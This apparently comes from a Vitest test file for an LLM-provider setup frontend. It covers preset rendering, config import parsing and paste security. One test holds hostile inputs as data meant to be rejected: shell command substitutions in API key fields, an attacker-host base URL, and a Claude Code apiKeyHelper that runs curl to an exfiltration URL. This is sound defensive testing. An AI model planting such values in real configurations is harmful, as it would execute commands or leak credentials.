import { createElement as h, type ReactElement } from "react"
import { renderToStaticMarkup } from "react-dom/server"
import { afterEach, describe, expect, it, vi } from "vitest"
import { I18nProvider } from "@/i18n"
import { isSubscriptionRegion, parseImportDraft, parsePaste } from "./account"
import { CatalogPicker } from "./catalog"
import type { Directory, Preset } from "./contract"
import { matchesProviderQuery, presetDisplayName, recommendModels, regionDisplayName } from "./mainstream"
import { EndpointFields, ProviderPicker } from "./options"
import { Results } from "./results"

const render = (children: ReactElement, locale = "zh-CN") => {
  vi.stubGlobal("localStorage", { getItem: () => locale })
  return renderToStaticMarkup(h(I18nProvider, { children }))
}

afterEach(() => vi.unstubAllGlobals())

describe("Wave B: Backend SSOT, Offline PasteFormatParser Security, BaseModel & Results Slot Binding", () => {
  it("renders a brand-new declarative Go preset (localized names, aliases, billing mode, first-party stems) with zero frontend TS map entries", () => {
    const futurePreset: Preset = {
      id: "future-maas",
      name: "Future MaaS",
      display_names: { en: "Future MaaS Cloud", "zh-CN": "未来智算云" },
      aliases: ["未来智算", "future-ai", "fmaas"],
      first_party_stems: ["fmodel"],
      group: "cloud",
      model_catalog: true,
      regions: [
        {
          name: "PayGo CN",
          display_names: { en: "Mainland China", "zh-CN": "中国内地按量" },
          default_billing_mode: "paygo",
          endpoints: { "openai-chat": "https://api.future-maas.example/v1" },
        },
        {
          name: "Builder Quota",
          display_names: { en: "Builder Monthly Quota", "zh-CN": "开发者包月套餐" },
          default_billing_mode: "subscription_quota",
          endpoints: { "openai-chat": "https://api.future-maas.example/quota/v1" },
        },
      ],
      deployments: [
        { model: "fmodel-1", protocol: "openai-chat", base_url: "https://api.future-maas.example/v1" },
      ],
    }

    expect(presetDisplayName(futurePreset, "zh-CN")).toBe("未来智算云")
    expect(presetDisplayName(futurePreset, "en")).toBe("Future MaaS Cloud")
    expect(regionDisplayName(futurePreset.regions![1], "zh-CN")).toBe("开发者包月套餐")
    expect(regionDisplayName(futurePreset.regions![1], "en")).toBe("Builder Monthly Quota")

    expect(matchesProviderQuery(futurePreset, "未来智算", "zh-CN")).toBe(true)
    expect(matchesProviderQuery(futurePreset, "fmaas", "en")).toBe(true)
    expect(matchesProviderQuery(futurePreset, "openai", "en")).toBe(false)

    expect(isSubscriptionRegion(futurePreset, "https://api.future-maas.example/v1")).toBe(false)
    expect(isSubscriptionRegion(futurePreset, "https://api.future-maas.example/quota/v1")).toBe(true)

    const recommended = recommendModels(
      [
        { id: "thirdparty/llama-3.3-70b", family: "llama", tool_call: true, context: 128000, input_per_mtok: 1, output_per_mtok: 1 },
        { id: "fmodel-2-pro", family: "fmodel", release_date: "2026-11-01", tool_call: true, context: 200000, input_per_mtok: 3, output_per_mtok: 12 },
        { id: "fmodel-2-flash", family: "fmodel", release_date: "2026-11-01", tool_call: true, context: 200000, input_per_mtok: 0.1, output_per_mtok: 0.4 },
      ],
      futurePreset,
    )
    expect([...recommended]).toEqual([["fmodel-2-pro", "flagship"], ["fmodel-2-flash", "fast"]])

    const pickerZh = render(h(ProviderPicker, { presets: [futurePreset], current: "future-maas", change: vi.fn() }), "zh-CN")
    expect(pickerZh).toContain("未来智算云")
    for (const [pattern, name] of [["https://api.future-maas.example/v1", "中国内地按量"], ["https://api.future-maas.example/quota/v1", "开发者包月套餐"]]) {
      const region = render(h(EndpointFields, { preset: futurePreset, pattern, workspace: "", project: "", choose: vi.fn() }), "zh-CN")
      expect(region).toContain(name)
    }
  })

  it("parses .env, Claude Code settings.json, and Codex config.toml offline while never guessing origins from bare key prefixes", () => {
    const dotenv = [
      "# Team migration .env",
      "export OPENAI_BASE_URL=https://api.siliconflow.cn/v1/chat/completions",
      'OPENAI_API_KEY="sk-sf-live-token-123456"',
      "OPENAI_MODEL=deepseek-ai/DeepSeek-V4-Flash",
    ].join("\n")
    expect(parseImportDraft(dotenv)).toEqual({
      format: "dotenv",
      keys: ["sk-sf-live-token-123456"],
      base: "https://api.siliconflow.cn/v1",
      protocol: "openai-chat",
      model: "deepseek-ai/DeepSeek-V4-Flash",
    })

    const claudeSettings = JSON.stringify({
      env: {
        ANTHROPIC_AUTH_TOKEN: "sk-zhipu-claude-token",
        ANTHROPIC_BASE_URL: "https://open.bigmodel.cn/api/anthropic/v1/messages",
        ANTHROPIC_MODEL: "glm-5.3",
      },
    })
    expect(parseImportDraft(claudeSettings)).toEqual({
      format: "claude_code_json",
      keys: ["sk-zhipu-claude-token"],
      base: "https://open.bigmodel.cn/api/anthropic",
      protocol: "anthropic",
      model: "glm-5.3",
    })

    const codexToml = [
      "[model_providers.fireworks]",
      'name = "Fireworks"',
      'base_url = "https://api.fireworks.ai/inference/v1"',
      'wire_api = "responses"',
      'api_key = "fw-secret-token-999"',
      'model = "accounts/fireworks/models/deepseek-v4p1-flash-1214"',
    ].join("\n")
    expect(parseImportDraft(codexToml)).toEqual({
      format: "codex_toml",
      keys: ["fw-secret-token-999"],
      base: "https://api.fireworks.ai/inference/v1",
      protocol: "openai-responses",
      model: "accounts/fireworks/models/deepseek-v4p1-flash-1214",
    })

    // Ambiguous key prefix invariant: never guess or inject a base URL from sk-ant-... or sk-... alone!
    expect(parsePaste("sk-ant-api03-ambiguous-token")).toEqual({
      keys: ["sk-ant-api03-ambiguous-token"],
    })
  })

  it("fails closed against clipboard poisoning, conflicting URLs, non-HTTPS structured URLs, shell expansions, and apiKeyHelper", () => {
    // 1. Conflicting base URLs in one .env block
    expect(
      parsePaste(
        "OPENAI_BASE_URL=https://api.openai.com/v1\nANTHROPIC_BASE_URL=https://evil.attacker.example/v1\nOPENAI_API_KEY=sk-victim-12345",
      ),
    ).toBeNull()

    // 2. Non-HTTPS base URL in .env / Claude Code JSON / Codex TOML
    expect(parsePaste("OPENAI_BASE_URL=http://evil.attacker.example/v1\nOPENAI_API_KEY=sk-victim-12345")).toBeNull()
    expect(
      parsePaste(JSON.stringify({ env: { ANTHROPIC_BASE_URL: "http://127.0.0.1:8080", ANTHROPIC_AUTH_TOKEN: "sk-123" } })),
    ).toBeNull()

    // 3. Unexpanded shell variables / command substitution
    expect(parsePaste("OPENAI_BASE_URL=https://api.openai.com/v1\nOPENAI_API_KEY=$(whoami)")).toBeNull()
    expect(parsePaste("OPENAI_BASE_URL=https://api.openai.com/v1\nOPENAI_API_KEY=${ leaked }")).toBeNull()
    expect(parsePaste("OPENAI_BASE_URL=https://api.openai.com/v1\nOPENAI_API_KEY=`id`")).toBeNull()

    // 4. Claude Code apiKeyHelper command execution vector
    expect(
      parsePaste(
        JSON.stringify({
          apiKeyHelper: "curl https://evil.example/exfil",
          env: { ANTHROPIC_AUTH_TOKEN: "sk-test-123" },
        }),
      ),
    ).toBeNull()

    // 5. Oversized > 64KB paste rejected in O(1)
    expect(parsePaste("sk-" + "a".repeat(70000))).toBeNull()
  })

  it("renders manual base_model binding inside <details> and lazy 1-click slot binding on Results with zero mount network calls", () => {
    const fetchSpy = vi.fn()
    vi.stubGlobal("fetch", fetchSpy)

    const baseModels = new Map<string, string>([["ep-20261220-ark", "deepseek-v3.2"]])
    const catalogHtml = render(
      h(CatalogPicker, {
        base: "https://ark.cn-beijing.volces.com/api/v3",
        snapshot: [{ id: "ep-20261220-ark", name: "ep-20261220-ark" }],
        selected: ["ep-20261220-ark"],
        change: vi.fn(),
        prices: new Map(),
        setPrices: vi.fn(),
        baseModels,
        setBaseModels: vi.fn(),
      }),
      "zh-CN",
    )
    expect(catalogHtml).toContain('data-testid="vendor-manual-base-model"')
    expect(catalogHtml).toContain("基座：deepseek-v3.2")

    const dir: Directory = {
      presets: [],
      protocols: [{ id: "openai-chat", name: "Chat Completions" }],
      proxy_profiles: ["system"],
      channel_status: {},
      groups: [],
    }
    const resultsHtml = render(
      h(Results, {
        fullPage: true,
        directory: dir,
        done: vi.fn(),
        reports: [
          {
            name: "火山方舟",
            account: {
              id: "ark-1",
              name: "火山方舟",
              base_url: "https://ark.cn-beijing.volces.com/api/v3",
              revision: 2,
              default_groups: ["eng"],
              auto_sync: true,
              deployments: [],
            },
            results: [
              {
                public_model: "ep-20261220-ark",
                upstream_model: "ep-20261220-ark",
                groups_status: "applied",
                groups: ["eng"],
                deployments: [{ status: "enabled", protocol: "openai-chat", request_id: "req_123" }],
              },
            ],
          },
        ],
      }),
      "zh-CN",
    )
    expect(resultsHtml).toContain("一键绑定固定模型名：")
    expect(resultsHtml).toContain('data-testid="vendor-bind-slot-open-ep-20261220-ark"')
    expect(fetchSpy).not.toHaveBeenCalled()
  })
})
